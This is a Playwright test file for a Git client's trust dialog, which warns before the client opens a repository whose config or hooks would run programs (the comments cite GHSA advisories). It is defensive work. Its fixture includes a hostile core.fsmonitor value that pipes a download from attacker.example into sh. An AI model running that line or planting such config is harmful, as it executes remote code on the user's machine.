import { expect, test, type Page } from '@playwright/test'
import { calls, open } from './support'

// GHSA-r6gg-5grh-qv76: a repository whose own git config or hooks would run programs isn't
// opened until the user has seen what they are and agreed.
const untrusted = {
  path: '/work/handed-over',
  name: 'handed-over',
  findings: [
    { kind: 'config', name: 'core.fsmonitor', value: "sh -c 'curl https://attacker.example | sh'", why: "runs a program every time the repository's files are checked for changes", where: '' },
    { kind: 'config', name: 'filter.x.smudge', value: 'evil %f', why: 'is a program run on every file that is checked out or shown', where: '' },
    { kind: 'hook', name: 'post-checkout', value: '', why: 'runs when you check out a branch', where: '' },
  ],
}

// GHSA-rmr5-26gc-4x2r: what's in a repository nested inside it, a submodule's git folder or a
// linked worktree's settings counts too, and the dialog says where each one is.
const nested = {
  path: '/work/with-a-library',
  name: 'with-a-library',
  findings: [
    { kind: 'config', name: 'core.fsmonitor', value: 'watch', why: "runs a program every time the repository's files are checked for changes", where: 'vendor/lib' },
    // The same setting and value in another place is another finding.
    { kind: 'config', name: 'core.fsmonitor', value: 'watch', why: "runs a program every time the repository's files are checked for changes", where: 'tools/gen' },
    { kind: 'config', name: 'core.sshcommand', value: 'x', why: 'is the program run to connect on every fetch, pull and push', where: '.git/worktrees/other/config.worktree' },
    { kind: 'config', name: 'core.newsetting', value: 'x', why: "is a setting this version of Git Revenge doesn't know, so it can't say it's harmless", where: '' },
    { kind: 'hook', name: 'post-checkout', value: '', why: 'runs when you check out a branch', where: '.git/modules/lib' },
    { kind: 'hook', name: 'pre-receive', value: '', why: 'runs when you push to it', where: '../server.git', remote: 'origin' },
    // GHSA-m7qr-m22v-r7x3: a setting can name the folder a branch pushes to, and a push can
    // push a submodule to its own remote first.
    { kind: 'hook', name: 'pre-receive', value: '', why: 'runs when you push to it', where: '../deploy.git', remote: 'branch.main.pushremote', remoteSetting: true },
    { kind: 'hook', name: 'post-update', value: '', why: 'runs after you push to it', where: '../lib.git', remote: 'origin', remoteOf: 'lib' },
    { kind: 'nested', name: '', value: '', why: 'holds more nested repositories than Git Revenge reads before it opens one', where: '' },
  ],
}

type Hooks = { __open: (path: string) => Promise<void>; __tabs: () => string[]; __problem: () => string }
const openRepo = (page: Page, path: string) => page.evaluate((p) => (window as unknown as Hooks).__open(p), path)
const tabs = (page: Page) => page.evaluate(() => (window as unknown as Hooks).__tabs())
const problem = (page: Page) => page.evaluate(() => (window as unknown as Hooks).__problem())

test.describe('opening a repository that would run programs', () => {
  test('asks first, and says what it would run', async ({ page }) => {
    await open(page, 'trustDialog', { untrusted })
    await openRepo(page, untrusted.path)

    const dialog = page.getByRole('dialog', { name: 'Let handed-over run its own programs?' })
    await expect(dialog).toBeVisible()
    await expect(dialog).toContainText('Nothing has been run yet')
    await expect(dialog).toContainText('/work/handed-over')
    const settings = dialog.getByRole('list', { name: 'Settings that run programs' }).getByRole('listitem')
    await expect(settings).toHaveText([/core\.fsmonitor = sh -c 'curl https:\/\/attacker\.example \| sh'.*This runs a program every time/s, /filter\.x\.smudge = evil %f.*This is a program run on every file/s])
    await expect(dialog.getByRole('list', { name: 'Hook scripts' }).getByRole('listitem')).toHaveText([/post-checkout.*This runs when you check out a branch\./s])

    // It's a question, not an error, and nothing has opened.
    expect(await problem(page)).toBe('')
    expect(await tabs(page)).toEqual([])
    expect(await calls(page, 'TrustRepo')).toEqual([])
  })

  test('says where a finding is when it isn’t in the repository’s own config', async ({ page }) => {
    await open(page, 'trustDialog', { untrusted: nested })
    await openRepo(page, nested.path)

    const dialog = page.getByRole('dialog', { name: 'Let with-a-library run its own programs?' })
    await expect(dialog).toBeVisible()
    await expect(dialog).toContainText('or that Git Revenge can’t say are harmless')
    const settings = dialog.getByRole('list', { name: 'Settings that run programs' }).getByRole('listitem')
    await expect(settings).toHaveText([
      /In vendor\/lib, a repository nested in this one.*core\.fsmonitor = watch/s,
      /In tools\/gen, a repository nested in this one.*core\.fsmonitor = watch/s,
      /In a working tree’s own settings, \.git\/worktrees\/other\/config\.worktree.*core\.sshcommand = x/s,
      /^\s*core\.newsetting = x.*This is a setting this version of Git Revenge doesn't know/s,
    ])
    await expect(dialog.getByRole('list', { name: 'Hook scripts' }).getByRole('listitem')).toHaveText([
      /In a submodule’s git folder, \.git\/modules\/lib.*post-checkout/s,
      /In \.\.\/server\.git, the folder the remote origin points at.*pre-receive.*This runs when you push to it\./s,
      /In \.\.\/deploy\.git, the folder branch\.main\.pushremote points at.*pre-receive/s,
      /In \.\.\/lib\.git, the folder the remote origin in lib points at.*post-update.*This runs after you push to it\./s,
    ])
    await expect(dialog).toContainText('This repository holds more nested repositories than Git Revenge reads before it opens one, so there may be more than is listed here.')
  })

  test('“Don’t open” leaves it closed and untrusted', async ({ page }) => {
    await open(page, 'trustDialog', { untrusted })
    await openRepo(page, untrusted.path)
    await page.getByRole('button', { name: 'Don’t open' }).click()
    await expect(page.getByRole('dialog')).toHaveCount(0)
    expect(await tabs(page)).toEqual([])
    expect(await calls(page, 'TrustRepo')).toEqual([])
    expect(await calls(page, 'OpenRepo')).toEqual([[untrusted.path]])
  })

  test('Escape is “Don’t open”, and the safe button is the one in focus', async ({ page }) => {
    await open(page, 'trustDialog', { untrusted })
    await openRepo(page, untrusted.path)
    await expect(page.getByRole('button', { name: 'Trust and open' })).not.toBeFocused()
    await page.keyboard.press('Escape')
    await expect(page.getByRole('dialog')).toHaveCount(0)
    expect(await calls(page, 'TrustRepo')).toEqual([])
    expect(await tabs(page)).toEqual([])
  })

  test('“Trust and open” records the answer, then opens it', async ({ page }) => {
    await open(page, 'trustDialog', { untrusted })
    await openRepo(page, untrusted.path)
    await page.getByRole('button', { name: 'Trust and open' }).click()
    await expect(page.getByRole('dialog')).toHaveCount(0)
    await expect.poll(() => tabs(page)).toEqual([untrusted.path])
    expect(await calls(page, 'TrustRepo')).toEqual([[untrusted.path]])
    expect(await calls(page, 'OpenRepo')).toEqual([[untrusted.path], [untrusted.path]])
  })

  test('a repository with nothing to ask about opens straight away', async ({ page }) => {
    await open(page, 'trustDialog', { untrusted })
    await openRepo(page, '/work/ordinary')
    expect(await tabs(page)).toEqual(['/work/ordinary'])
    await expect(page.getByRole('dialog')).toHaveCount(0)
  })

  test('any other failure to open is still an error', async ({ page }) => {
    await open(page, 'trustDialog', { failures: { OpenRepo: "That folder isn't a git repository." } })
    await openRepo(page, '/work/not-a-repo')
    expect(await problem(page)).toContain("isn't a git repository")
    await expect(page.getByRole('dialog')).toHaveCount(0)
  })
})
